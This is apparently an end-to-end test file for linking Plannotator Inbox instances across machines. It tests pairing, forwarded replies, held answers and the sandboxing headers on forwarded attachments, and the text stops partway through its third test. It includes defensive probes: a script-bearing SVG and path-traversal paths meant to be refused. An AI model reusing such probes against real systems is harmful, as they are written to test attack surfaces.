/**
 * Linked machines, end to end (docs/agent-guides/inbox-machines.md; PLAN.md
 * Phase 1). Three real Inboxes, each `plannotator inbox --background` (the CLI
 * from source, or the compiled binary when PLANNOTATOR_INBOX_TEST_BINARY names
 * one) under its own temp HOME and PLANNOTATOR_DATA_DIR, with Phones OFF (as
 * released), PLANNOTATOR_INBOX_CONNECT=0, PLANNOTATOR_UPDATE_CHECK=0 and no
 * browser. They link through the real CLI pairing. The transport is the
 * tailnet one (HTTP to the other Inbox's device door); on one computer its
 * address is the other Inbox's loopback port, given with `--address` and
 * `--back`. A `tailscale` stand-in on each PATH records any call and fails,
 * and the test asserts nothing ever ran it.
 *
 *  1. B offers, A links both ways; each sees the other online.
 *  2. An agent on B asks; A's merged list and event stream show it; the
 *     person answers from A through the forward; B's agent reads the answer
 *     (read_thread over MCP).
 *  3. B sleeps (its Inbox killed): A shows it offline, keeps its rows, and
 *     holds the answer; B starts again, and the answer lands exactly once.
 *  4. Late words: an agent writes again after the person read; the held
 *     reply is refused by `seen_through_seq` (rule 11), with a notice.
 *  5. No echo with links both ways: C links with B only; every view holds
 *     each thread once, and A never sees C's thread; a machine's token asking
 *     the merged view is refused.
 *  6. Unlink removes both sides, revokes both tokens, and tells about a
 *     write still held; a machine asleep during Unlink cleans up at its next
 *     contact.
 */
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Client, StreamableHTTPClientTransport } from "@modelcontextprotocol/client";
import type { TailscaleRunner } from "@plannotator/shared/tailscale";
import type { InboxListRow } from "@plannotator/core/inbox-types";
import { INBOX_WAKES_META_KEY } from "@plannotator/shared/inbox/connection";
import { InboxStore } from "@plannotator/shared/inbox/store";
import { InboxLinks } from "./inbox-links";
import { heldWords } from "../inbox/api";
import { startInboxServer } from "./inbox";
import { machineHeldWords } from "./inbox-machines";
import { createInboxDevices, takeDownInboxTailnet, UNLINKED_REFUSAL_KEPT_MS } from "./inbox-devices";
import { readTailnetDoorRecord, writeTailnetDoorRecord } from "./inbox-tailnet-door";
import { savedConfig } from "../../tests/helpers/saved-config";
import {
  createInboxWorld,
  destroyInboxWorld,
  registry,
  removeStubbedHtml,
  stopInbox,
  stubBuiltHtml,
  waitFor,
  worldEnv,
  type InboxWorld,
} from "../../tests/helpers/inbox-world";
import { realProcessTimeout } from "../../tests/helpers/real-process-timeout";
realProcessTimeout();

type Json = Record<string, any>;

const SESSION = "ses_machines_e2e";

interface Machine {
  w: InboxWorld;
  name: string;
  id: string;
  calls: string;
}

const env = (m: Machine) => ({ ...(process.env as Record<string, string>), ...worldEnv(m.w), PLANNOTATOR_UPDATE_CHECK: "0" });
const base = (m: Machine) => `http://127.0.0.1:${registry(m.w).port}`;

function cli(m: Machine, ...args: string[]): { code: number; out: string; err: string } {
  const run = Bun.spawnSync([join(m.w.bin, "plannotator"), "inbox", ...args], { env: env(m), cwd: m.w.root });
  return { code: run.exitCode ?? -1, out: run.stdout.toString(), err: run.stderr.toString() };
}

function start(m: Machine): void {
  const run = cli(m, "--background");
  if (run.code !== 0) throw new Error(`inbox --background failed: ${run.err}`);
}

async function getJson(m: Machine, path: string): Promise<Json> {
  const response = await fetch(`${base(m)}${path}`);
  return (await response.json()) as Json;
}

/** A write as the window sends it: same origin, this Inbox's page session. */
async function windowPost(m: Machine, path: string, body: Json): Promise<Response> {
  const health = await getJson(m, "/api/inbox/health");
  return fetch(`${base(m)}${path}`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Origin: base(m) },
    body: JSON.stringify({ serverSession: health.serverSession, ...body }),
  });
}

const machinesOf = async (m: Machine) => (await getJson(m, "/api/inbox/machines")).machines as Json[];
const stateOf = async (m: Machine, other: Machine) => (await machinesOf(m)).find((x) => x.id === other.id)?.state ?? null;
const mergedRows = async (m: Machine) =>
  ((await getJson(m, "/api/inbox/threads?machines=1")).sections as Json[]).flatMap((section) => section.threads as Json[]);
const linksFile = (m: Machine) => JSON.parse(readFileSync(join(m.w.dataDir, "inbox", "machines.json"), "utf8")) as Json;

/** Link `from` to `to` through the CLI, as the person does: the code on `to`, pasted on `from`. */
function link(from: Machine, to: Machine): string {
  const offered = cli(to, "link", "--offer");
  expect(offered.code).toBe(0);
  const code = offered.out.trim();
  expect(code).toStartWith("plannotator://link?v=1&id=");
  const linked = cli(from, "link", code, "--address", base(to), "--back", base(from));
  if (linked.code !== 0) throw new Error(`link failed: ${linked.err}`);
  expect(linked.out).toContain("both ways");
  return code;
}

/** An agent session on a machine: send_message and read_thread over the real MCP client. */
async function agentOn(m: Machine) {
  const client = new Client({ name: "inbox-machines-e2e", version: "1.0.0" });
  await client.connect(new StreamableHTTPClientTransport(new URL(`${base(m)}/mcp`)));
  return {
    client,
    send: async (body: string, extra: Json = {}) =>
      (
        (await client.callTool({
          name: "send_message",
          arguments: { project_path: m.w.project, agent_session: SESSION, agent_name: "Claude Code", agent_host: "claude-code", body, ...extra },
        })) as { structuredContent: { thread_id: string; message_id: string } }
      ).structuredContent,
    /** The person's newest message in the thread, as this session reads it. */
    lastReply: async (threadId: string) => {
      const read = (await client.callTool({ name: "read_thread", arguments: { thread_id: threadId, agent_session: SESSION } })) as {
        structuredContent: { thread: { messages: { id: string; body: string; author: { kind: string } }[] } };
      };
      return read.structuredContent.thread.messages.findLast((m) => m.author.kind === "person");
    },
  };
}

const QUESTION = (n: number) => [`Refund webhook, question ${n}.`, "", ":::question", `Retry the 409, case ${n}?`, "", "- [ ] Retry", "- [ ] Alert", ":::"].join("\n");

/** A row as 0.29.53 lists it. */
const LINKED_ROW = {
  thread_id: "msg_01K0000000000000000000000S", project_id: "prj_x", project: { id: "prj_x", name: "x" }, subject: "Old", thread_name: null, latest_preview: null,
  author: { kind: "agent", host: "codex", session: "ses_x", name: null }, created_at: "2026-10-30T00:00:00Z", last_at: "2026-10-30T00:00:00Z", last_author: "agent",
  message_count: 1, resolved_at: null, questions: { open: 0, picked: 0, stopped: false, holds_up: [], prompt: null }, waiting_on_person: false,
  section: "new", unread: true, answered_not_sent: false, waiting_since: null, unseen: 1, sent: null, guide: false,
} satisfies InboxListRow;

/** Read the merged event stream of a machine until `want` is seen. `subscribed`: called at its first `machines` snapshot (sent once the stream listens). */
async function streamUntil(
  m: Machine,
  want: (event: string, data: Json) => boolean,
  timeoutMs = 15_000,
  subscribed: () => void = () => {},
): Promise<{ event: string; data: Json }[]> {
  const abort = new AbortController();
  const seen: { event: string; data: Json }[] = [];
  const timer = setTimeout(() => abort.abort(), timeoutMs);
  try {
    const response = await fetch(`${base(m)}/api/inbox/events?machines=1`, { signal: abort.signal });
    const decoder = new TextDecoder();
    let buffer = "";
    for await (const chunk of response.body as unknown as AsyncIterable<Uint8Array>) {
      buffer += decoder.decode(chunk, { stream: true });
      let cut: number;
      while ((cut = buffer.indexOf("\n\n")) >= 0) {
        const frame = buffer.slice(0, cut);
        buffer = buffer.slice(cut + 2);
        const event = /^event: (.+)$/m.exec(frame)?.[1] ?? "message";
        const data = /^data: (.+)$/m.exec(frame)?.[1];
        if (!data) continue;
        const parsed = { event, data: JSON.parse(data) as Json, id: /^id: /m.test(frame) };
        // Other machines' frames never carry an id: the local seq and Last-Event-ID stay this Inbox's.
        if (event === "machine" || event === "machines" || event === "outbox") expect(parsed.id).toBe(false);
        seen.push(parsed);
        if (event === "machines") subscribed();
        if (want(event, parsed.data)) return seen;
      }
    }
  } catch {
    // Timed out: the caller's expectation fails below.
  } finally {
    clearTimeout(timer);
    abort.abort();
  }
  return seen;
}

describe("linked machines, on three real Inboxes", () => {
  let stubs: string[] = [];
  const machines: Machine[] = [];
  let A: Machine;
  let B: Machine;
  let C: Machine;

  beforeAll(async () => {
    stubs = stubBuiltHtml();
    for (const name of ["a", "b", "c"]) {
      const w = createInboxWorld(`plannotator-machines-${name}-`, `machine-${name}`, "machines");
      const calls = join(w.root, "tailscale-calls.txt");
      // Never the real tailscale: a stand-in that records a call and fails.
      writeFileSync(join(w.bin, "tailscale"), `#!/bin/sh\necho "tailscale $*" >> '${calls}'\nexit 1\n`);
      chmodSync(join(w.bin, "tailscale"), 0o755);
      const m: Machine = { w, name, id: "", calls };
      start(m);
      machines.push(m);
    }
    [A, B, C] = machines as [Machine, Machine, Machine];
    for (const m of machines) {
      // An Inbox that never linked keeps no machines file and no outbox folder.
      expect(existsSync(join(m.w.dataDir, "inbox", "machines.json"))).toBe(false);
      expect(existsSync(join(m.w.dataDir, "inbox", "outbox"))).toBe(false);
    }
    for (const m of machines) m.id = (await getJson(m, "/api/inbox/health")).inbox_id as string;
    // Never linked, Phones off: any device request is the unknown route it always was.
    expect((await fetch(`${base(A)}/api/inbox/device/health`, { headers: { Authorization: "Bearer tok_x" } })).status).toBe(404);
  }, 60_000);

  afterAll(async () => {
    for (const m of machines) {
      // Rule: nothing here may change the system's Tailscale.
      expect(existsSync(m.calls)).toBe(false);
      await destroyInboxWorld(m.w);
    }
    removeStubbedHtml(stubs);
  });

  test("1. one code links two machines both ways, with Phones off", async () => {
    expect((await getJson(B, "/api/inbox/health")).inbox_id).toBe(B.id);
    expect((await getJson(B, "/api/inbox/health")).machine_links).toBe(1);
    link(A, B);
    await waitFor("A sees B online", async () => (await stateOf(A, B)) === "online");
    await waitFor("B sees A online", async () => (await stateOf(B, A)) === "online");
    expect(linksFile(A).links.map((l: Json) => l.id)).toEqual([B.id]);
    expect(linksFile(B).links.map((l: Json) => l.id)).toEqual([A.id]);
    expect((await machinesOf(A)).find((x) => x.id === B.id)!.both_ways).toBe(true);
    // The token is kept 0600 and never shown by a route.
    expect(readFileSync(join(A.w.dataDir, "inbox", "machines.json")).length).toBeGreaterThan(0);
    expect(JSON.stringify(await machinesOf(A))).not.toContain("tok_");
    // Phones stay off: no phone pairing, no phone routes.
    expect((await windowPost(A, "/api/inbox/pairing", {})).status).toBe(404);
    // The CLI lists it.
    expect(cli(A, "link", "--list").out).toContain(B.id);

    // Re-pairing (rule 19) replaces the link on both sides, and the old tokens die on both doors.
    const oldAB = linksFile(A).links[0].token as string;
    const oldBA = linksFile(B).links[0].token as string;
    const code = link(A, B);
    expect(linksFile(A).links).toHaveLength(1);
    expect(linksFile(B).links).toHaveLength(1);
    for (const [m, token] of [
      [B, oldAB],
      [A, oldBA],
    ] as const) {
      const answer = await fetch(`${base(m)}/api/inbox/device/health`, { headers: { Authorization: `Bearer ${token}` } });
      expect(((await answer.json()) as Json).code).toBe("device_revoked");
    }
    await waitFor("A sees B online again", async () => (await stateOf(A, B)) === "online");
    await waitFor("B sees A online again", async () => (await stateOf(B, A)) === "online");
    // A code links once.
    const again = cli(A, "link", code, "--address", base(B), "--back", base(A));
    expect(again.code).toBe(1);
    expect(again.err).toContain("no longer open");
    // A link to this Inbox's own code is refused.
    const own = cli(A, "link", cli(A, "link", "--offer").out.trim(), "--address", base(A), "--back", base(A));
    expect(own.code).toBe(1);
    expect(own.err).toContain("own link code");
  }, 60_000);

  test("2. an agent on B asks; the person answers from A; B's agent reads the answer", async () => {
    const agent = await agentOn(B);
    try {
      // A's merged stream (opened first, as a window holds it) raises B's question as a live record of B's.
      // The stream may outrun the send, so stop on B's first live message (a project record comes before it), not on `sent`.
      let listening!: () => void;
      const subscribed = new Promise<void>((resolve) => (listening = resolve));
      const watching = streamUntil(
        A,
        (event, data) => event === "machine" && data.machine === B.id && data.live === true && data.record?.message?.id !== undefined,
        15_000,
        listening,
      );
      await subscribed;
      const sent = await agent.send(QUESTION(1), { thread: "case-1" });
      const frames = await watching;
      expect(frames.find((f) => f.event === "machines")).toBeDefined();
      expect(frames.some((f) => f.event === "machine" && f.data.record?.message?.id === sent.message_id)).toBe(true);
      const row = await waitFor("B's thread in A's merged list", async () => (await mergedRows(A)).find((r) => r.thread_id === sent.thread_id));
      expect(row.machine).toBe(B.id);
      // A holds a cursor of B's list (the window's cue to read the merged list again); A's own has none.
      const views = await machinesOf(A);
      expect(typeof views.find((x) => x.id === B.id)!.list_cursor).toBe("number");
      expect(views.find((x) => x.self)!.list_cursor).toBeNull();
      // Both keep snoozes, and A says so of B (its list said so): A's window offers Snooze on B's rows.
      expect(views.map((x) => x.snoozes)).toEqual([true, true]);
      // A's own list (no machines=1) stays A's own.
      expect(((await getJson(A, "/api/inbox/threads")).sections as Json[]).flatMap((s) => s.threads).some((r: Json) => r.thread_id === sent.thread_id)).toBe(false);
      // The person opens the thread from A (a read forwarded to B), then presses Send.
      const opened = await getJson(A, `/api/inbox/m/${B.id}/threads/${sent.thread_id}`);
      expect(opened.thread.messages[0].id).toBe(sent.message_id);
      const answered = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
        idempotency_key: "window-answer-1",
        words: "Retry with the same key.",
        seen_through_seq: opened.cursor,
      });
      expect(answered.status).toBe(200);
      expect(answered.headers.get("x-plannotator-outbox")).toBe("delivered");
      const reply = (await answered.json()) as Json;
      const read = await agent.lastReply(sent.thread_id);
      expect(read!.body).toContain("Retry with the same key.");
      expect(read!.id).toBe(reply.reply.id);
      // A retried Send (the page lost the answer) answers the same reply and writes nothing.
      const again = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
        idempotency_key: "window-answer-1",
        words: "Retry with the same key.",
        seen_through_seq: opened.cursor,
      });
      expect(again.status).toBe(200);
      expect(again.headers.get("idempotent-replayed")).toBe("true");
      expect(((await again.json()) as Json).reply.id).toBe(reply.reply.id);
      const thread = await getJson(B, `/api/inbox/threads/${sent.thread_id}`);
      expect(thread.thread.messages.filter((m: Json) => m.author.kind === "person")).toHaveLength(1);

      // An SVG on B, opened from A: the forward keeps B's sandbox, so its script never runs on A's origin.
      const svg = join(B.w.project, "diagram.svg");
      writeFileSync(svg, '<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><script>parent.postMessage("ran","*")</script><rect width="4" height="4"/></svg>');
      const drawn = await agent.send("The diagram.", { thread: "case-1", attachments: [svg] });
      const withFile = await getJson(A, `/api/inbox/m/${B.id}/threads/${drawn.thread_id}`);
      const attachment = (withFile.thread.messages as Json[]).find((m) => m.id === drawn.message_id)!.attachments[0] as Json;
      const image = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${attachment.id}/image`);
      expect(image.status).toBe(200);
      expect(image.headers.get("content-type")).toContain("image/svg+xml");
      expect(image.headers.get("content-security-policy")).toStartWith("sandbox");
      expect(image.headers.get("cross-origin-resource-policy")).toBe("same-origin");
      expect(image.headers.get("x-content-type-options")).toBe("nosniff");
      const download = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${attachment.id}/download`);
      expect(download.status).toBe(200);
      expect(download.headers.get("content-security-policy")).toStartWith("sandbox");
      await download.arrayBuffer();

      // An HTML page on B with a folder, opened from A in a tab of its own (the owner, 2026-11-16): made on A from B's
      // existing door routes (`view`, `html-assets`), under exactly the headers B's own new tab gets.
      const site = join(B.w.project, "site");
      mkdirSync(site, { recursive: true });
      writeFileSync(join(site, "pricing.html"), '<!doctype html><html><head><link rel="stylesheet" href="style.css"></head><body><h1>Pricing</h1></body></html>');
      writeFileSync(join(site, "style.css"), "h1 { color: rebeccapurple }");
      const pageSent = await agent.send("The pricing page.", { thread: "case-1", attachments: [join(site, "pricing.html")] });
      const withPage = await getJson(A, `/api/inbox/m/${B.id}/threads/${pageSent.thread_id}`);
      const htmlFile = (withPage.thread.messages as Json[]).find((m) => m.id === pageSent.message_id)!.attachments[0] as Json;
      const farTab = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${htmlFile.id}/page`, { redirect: "manual", headers: { "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate" } });
      const localTab = await fetch(`${base(B)}/api/inbox/attachments/${htmlFile.id}/page`, { redirect: "manual" });
      expect([farTab.status, localTab.status]).toEqual([303, 303]);
      const localAt = localTab.headers.get("location")!;
      expect(localAt).toMatch(/^\/api\/html-assets\/[A-Za-z0-9_-]+\/pricing\.html$/);
      // The same file under the same token, through the forward.
      const farAt = farTab.headers.get("location")!;
      expect(farAt).toBe(`/api/inbox/m/${B.id}${localAt.replace(/^\/api/, "")}`);
      for (const name of ["cache-control", "referrer-policy"]) expect([name, farTab.headers.get(name)]).toEqual([name, localTab.headers.get(name)]);
      // The page as the tab gets it: the same document headers as B's own (the sandbox, no network), on A's origin.
      const farDoc = await fetch(`${base(A)}${farAt}`, { headers: { "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document" } });
      const localDoc = await fetch(`${base(B)}${localAt}`);
      expect(farDoc.status).toBe(200);
      for (const name of ["content-type", "content-security-policy", "x-content-type-options", "cache-control", "access-control-allow-origin"]) {
        expect([name, farDoc.headers.get(name)]).toEqual([name, localDoc.headers.get(name)]);
      }
      expect(farDoc.headers.get("content-security-policy")).toStartWith("sandbox allow-scripts allow-modals");
      expect(farDoc.headers.get("content-security-policy")).not.toContain("allow-same-origin");
      expect(await farDoc.text()).toContain("<h1>Pricing</h1>");
      await localDoc.arrayBuffer();
      // Its stylesheet, asked as the sandboxed page asks (an opaque origin: cross-site), loads through the forward.
      const style = await fetch(new URL("style.css", `${base(A)}${farAt}`), { headers: { "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors", "Sec-Fetch-Dest": "style" } });
      expect(style.status).toBe(200);
      expect(style.headers.get("content-type")).toContain("text/css");
      expect(style.headers.get("content-security-policy")).toStartWith("sandbox");
      expect(await style.text()).toContain("rebeccapurple");
      // A font or module script asks in CORS mode with `Origin: null`: allowed, as on B.
      const cors = await fetch(new URL("style.css", `${base(A)}${farAt}`), { headers: { "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "cors", Origin: "null" } });
      expect([cors.status, cors.headers.get("access-control-allow-origin")]).toEqual([200, "*"]);
      await cors.arrayBuffer();
      // Nothing else under the forward opens cross-site: B's threads, the page route, the view.
      for (const route of [`threads/${pageSent.thread_id}`, `attachments/${htmlFile.id}/page`, `attachments/${htmlFile.id}/view`]) {
        const refused = await fetch(`${base(A)}/api/inbox/m/${B.id}/${route}`, { headers: { "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors" } });
        expect([route, refused.status]).toEqual([route, 403]);
        await refused.arrayBuffer();
      }
      // The sent version: the page itself, its folder named through the forward, under B's own sent-page headers.
      const farSent = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${htmlFile.id}/page?version=sent`);
      const localSent = await fetch(`${base(B)}/api/inbox/attachments/${htmlFile.id}/page?version=sent`);
      expect([farSent.status, localSent.status]).toEqual([200, 200]);
      for (const name of ["content-type", "content-security-policy", "x-content-type-options", "cache-control", "cross-origin-resource-policy", "referrer-policy"]) {
        expect([name, farSent.headers.get(name)]).toEqual([name, localSent.headers.get(name)]);
      }
      const sentBody = await farSent.text();
      expect(sentBody).toContain(`<base href="/api/inbox/m/${B.id}/html-assets/`);
      expect(sentBody).not.toContain('"/api/html-assets/');
      await localSent.arrayBuffer();
      // The viewer in the thread: its page names its folder through the forward too.
      const viewed = await getJson(A, `/api/inbox/m/${B.id}/attachments/${htmlFile.id}/view`);
      expect(viewed.html).toContain(`<base href="/api/inbox/m/${B.id}/html-assets/`);
      // A Markdown file on B (the owner, 2026-11-16: "Yes, for linked computers only"): its pictures and a document
      // next to it open from A as B's own window shows them, through B's window routes on its door for a machine only.
      const docs = join(B.w.project, "docs");
      mkdirSync(docs, { recursive: true });
      const png = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==", "base64");
      writeFileSync(join(docs, "shot.png"), png);
      writeFileSync(join(docs, "plan.md"), "# Plan\n\n![shot](shot.png)\n\nSee [the notes](notes.md).\n");
      writeFileSync(join(docs, "notes.md"), "# Notes\n\nNext to the plan.\n");
      const mdSent = await agent.send("The plan.", { thread: "case-1", attachments: [join(docs, "plan.md")] });
      const withMd = await getJson(A, `/api/inbox/m/${B.id}/threads/${mdSent.thread_id}`);
      const mdFile = (withMd.thread.messages as Json[]).find((m) => m.id === mdSent.message_id)!.attachments[0] as Json;
      const farShot = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${mdFile.id}/markdown-image?path=shot.png&version=current`, { headers: { "Sec-Fetch-Site": "same-origin" } });
      const localShot = await fetch(`${base(B)}/api/inbox/attachments/${mdFile.id}/markdown-image?path=shot.png&version=current`);
      expect([farShot.status, localShot.status]).toEqual([200, 200]);
      for (const name of ["content-type", "content-security-policy", "x-content-type-options", "cross-origin-resource-policy", "etag", "cache-control"]) {
        expect([name, farShot.headers.get(name)]).toEqual([name, localShot.headers.get(name)]);
      }
      expect(Buffer.from(await farShot.arrayBuffer()).equals(png)).toBe(true);
      await localShot.arrayBuffer();
      // Only what the file shows, inside its folder: B's own refusals come back.
      for (const path of ["notes.md", "../site/style.css", join(docs, "shot.png").replace(/shot\.png$/, "other.png")]) {
        const refused = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${mdFile.id}/markdown-image?path=${encodeURIComponent(path)}&version=current`, { headers: { "Sec-Fetch-Site": "same-origin" } });
        expect([path, refused.status >= 400]).toEqual([path, true]);
        await refused.arrayBuffer();
      }
      // The window's own read (same-origin); a bare call through the forward is refused, as for a file a message names.
      const windowRead = async (path: string) => (await (await fetch(`${base(A)}${path}`, { headers: { "Sec-Fetch-Site": "same-origin" } })).json()) as Json;
      const bare = await fetch(`${base(A)}/api/inbox/m/${B.id}/attachments/${mdFile.id}/linked-page?path=notes.md`);
      expect([bare.status, ((await bare.json()) as Json).code]).toEqual([403, "window_only"]);
      const linkedMd = await windowRead(`/api/inbox/m/${B.id}/attachments/${mdFile.id}/linked-page?path=notes.md`);
      expect([linkedMd.name, linkedMd.html, linkedMd.url]).toEqual(["notes.md", null, null]);
      expect(linkedMd.text).toContain("Next to the plan.");
      // An HTML page's sibling page, in the viewer: its folder named through the forward, its new tab too.
      writeFileSync(join(site, "faq.html"), '<!doctype html><html><head><link rel="stylesheet" href="style.css"></head><body><h1>FAQ</h1></body></html>');
      const linkedHtml = await windowRead(`/api/inbox/m/${B.id}/attachments/${htmlFile.id}/linked-page?path=faq.html`);
      expect(linkedHtml.html).toContain(`<base href="/api/inbox/m/${B.id}/html-assets/`);
      expect(linkedHtml.url).toMatch(new RegExp(`^/api/inbox/m/${B.id}/html-assets/[A-Za-z0-9_-]+/faq\\.html$`));
      const faqTab = await fetch(`${base(A)}${linkedHtml.url}`, { headers: { "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate" } });
      expect([faqTab.status, faqTab.headers.get("content-security-policy")]).toEqual([200, "sandbox allow-scripts allow-modals; connect-src 'none'"]);
      await faqTab.arrayBuffer();
      // Not cross-site, and never a phone's: B's door answers them for a linked machine only.
      for (const route of [`attachments/${mdFile.id}/markdown-image?path=shot.png`, `attachments/${mdFile.id}/linked-page?path=notes.md`]) {
        const refused = await fetch(`${base(A)}/api/inbox/m/${B.id}/${route}`, { headers: { "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors" } });
        expect([route, refused.status]).toEqual([route, 403]);
        await refused.arrayBuffer();
      }
      // B's door is unchanged: it still has no page route, for a linked machine as for a phone.
      const tokenForB = linksFile(A).links.find((l: Json) => l.id === B.id).token as string;
      const atDoor = await fetch(`${base(B)}/api/inbox/device/attachments/${htmlFile.id}/page`, { headers: { Authorization: `Bearer ${tokenForB}` } });
      expect(atDoor.status).toBe(404);
      expect(((await atDoor.json()) as Json).code).toBe("device_route_not_found");

      // A file sent to B from A's window: never held, streamed through by its route; A's page session is checked here, never sent on.
      const { serverSession } = await getJson(A, "/api/inbox/health");
      const upload = (session: string) =>
        fetch(`${base(A)}/api/inbox/m/${B.id}/uploads?name=pasted-text-2026-11-01-2110.txt&idempotency_key=window-upload-${session.slice(0, 4)}&serverSession=${session}`, {
          method: "POST",
          headers: { "Content-Type": "text/plain", Origin: base(A) },
          body: "notes for B",
        });
      expect((await upload("0".repeat(32))).status).toBe(409);
      const uploaded = await upload(serverSession);
      expect(uploaded.status).toBe(200);
      expect(uploaded.headers.get("x-plannotator-outbox")).toBeNull();
      const upload_ = ((await uploaded.json()) as Json).upload as Json;
      expect(upload_).toBeDefined();
      // Its words read back from A's window (a long paste put back, approval "inbox-paste-attachment"): forwarded to B,
      // whose pending upload it is; A holds no such upload.
      const text = await fetch(`${base(A)}/api/inbox/m/${B.id}/uploads/${upload_.upload_id}/text`);
      expect(text.status).toBe(200);
      expect(((await text.json()) as Json).text).toBe("notes for B");
      expect((await fetch(`${base(A)}/api/inbox/uploads/${upload_.upload_id}/text`)).status).toBe(404);
    } finally {
      await agent.client.close().catch(() => {});
    }
  }, 90_000);

  test("2b. B's live sessions move its row on A with no record written: A's copy of the row does not go stale", async () => {
    const agent = await agentOn(B);
    try {
      const sent = (
        (await agent.client.callTool({
          name: "send_message",
          arguments: { project_path: B.w.project, agent_session: "ses_machines_wakes", agent_name: "Claude Code", agent_host: "claude-code", body: "Shipped. Anything else?", thread: "case-wakes" },
          _meta: { [INBOX_WAKES_META_KEY]: true },
        })) as { structuredContent: { thread_id: string; message_id: string } }
      ).structuredContent;
      const health = await getJson(B, "/api/inbox/health");
      await waitFor("A has B's row", async () => (await mergedRows(A)).some((r) => r.thread_id === sent.thread_id));
      const opened = await getJson(A, `/api/inbox/m/${B.id}/threads/${sent.thread_id}`);
      expect((await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, { idempotency_key: "wakes-1", words: "Bump the version too.", seen_through_seq: opened.cursor })).status).toBe(200);
      const delivery = async () => (await mergedRows(A)).find((r) => r.thread_id === sent.thread_id)?.delivery;
      await waitFor("the reply queued on A's copy", async () => (await delivery())?.reason === "away");
      const cursor = (await getJson(B, "/api/inbox/threads")).cursor;
      // The session comes back: a poll, which writes nothing on B.
      const polled = await fetch(`${base(B)}/api/inbox/bridge/poll`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${registry(B.w).token}` },
        body: JSON.stringify({ session: "ses_machines_wakes", host: "claude-code", waitMs: 0, project_path: B.w.project, busy: false, idle_since: Date.now(), serverSession: health.serverSession }),
      });
      expect(polled.status).toBe(200);
      await waitFor("A's copy follows", async () => (await delivery())?.reason === "idle");
      expect((await getJson(B, "/api/inbox/threads")).cursor).toBe(cursor);
    } finally {
      await agent.client.close().catch(() => {});
    }
  }, 60_000);

  test("2c. the skill list's project skills come from the machine the thread's agent runs on, both ways (#3112)", async () => {
    const put = (m: Machine, dir: string, name: string) => {
      mkdirSync(join(m.w.project, dir, name), { recursive: true });
      writeFileSync(join(m.w.project, dir, name, "SKILL.md"), `---\nname: ${name}\ndescription: ${m.name}'s project.\n---\n\n# ${name}\n`);
    };
    put(A, ".claude/skills", "a-project-skill");
    put(B, ".agents/skills", "b-project-skill");
    const onA = await agentOn(A);
    const onB = await agentOn(B);
    try {
      const fromA = await onA.send("Skills check on A.", { thread: "skills-a" });
      const fromB = await onB.send("Skills check on B.", { thread: "skills-b" });
      const names = async (m: Machine, path: string) => ((await getJson(m, path)).project_skills as Json[]).map((s) => s.name);
      expect(await names(A, `/api/inbox/m/${B.id}/skills?thread=${fromB.thread_id}`)).toEqual(["b-project-skill"]);
      expect(await names(B, `/api/inbox/m/${A.id}/skills?thread=${fromA.thread_id}`)).toEqual(["a-project-skill"]);
      expect(await names(A, `/api/inbox/skills?thread=${fromA.thread_id}`)).toEqual(["a-project-skill"]);
    } finally {
      await onA.client.close().catch(() => {});
      await onB.client.close().catch(() => {});
    }
  }, 60_000);

  test("3. B asleep: its rows stay, the answer is held, and lands exactly once when B is back", async () => {
    const agent = await agentOn(B);
    const sent = await agent.send(QUESTION(2), { thread: "case-2" });
    await waitFor("A has B's new row", async () => (await mergedRows(A)).some((r) => r.thread_id === sent.thread_id));
    const opened = await getJson(A, `/api/inbox/m/${B.id}/threads/${sent.thread_id}`);
    await agent.client.close().catch(() => {});

    const before = registry(B.w).port;
    await stopInbox(B.w);
    await waitFor("A sees B offline", async () => (await stateOf(A, B)) === "offline", 30_000);
    // Its rows stay, from the link's memory (rule 2: nothing on disk).
    expect((await mergedRows(A)).some((r) => r.thread_id === sent.thread_id && r.machine === B.id)).toBe(true);
    // A read of a sleeping machine says so.
    const read = await fetch(`${base(A)}/api/inbox/m/${B.id}/threads/${sent.thread_id}`);
    expect(read.status).toBe(503);
    expect(((await read.json()) as Json).code).toBe("machine_offline");

    // The person answers anyway: held, "Will send when B is back" (rule 12: never "delivered" before B says so).
    const held = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
      idempotency_key: "window-held-1",
      words: "Alert, do not retry.",
      seen_through_seq: opened.cursor,
    });
    expect(held.status).toBe(202);
    const heldBody = (await held.json()) as Json;
    expect(["queued", "sending"]).toContain(heldBody.outbox.state);
    expect(heldBody.machine.state).toBe("offline");
    const waitingList = await getJson(A, "/api/inbox/outbox");
    expect(waitingList.waiting.map((e: Json) => e.key)).toEqual(["window-held-1"]);
    // The same Send pressed again while B sleeps queues nothing new (rule 1).
    const twice = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
      idempotency_key: "window-held-1",
      words: "Alert, do not retry.",
      seen_through_seq: opened.cursor,
    });
    expect(twice.status).toBe(202);
    expect((await getJson(A, "/api/inbox/outbox")).waiting).toHaveLength(1);
    // The outbox is on A's disk, in its own file.
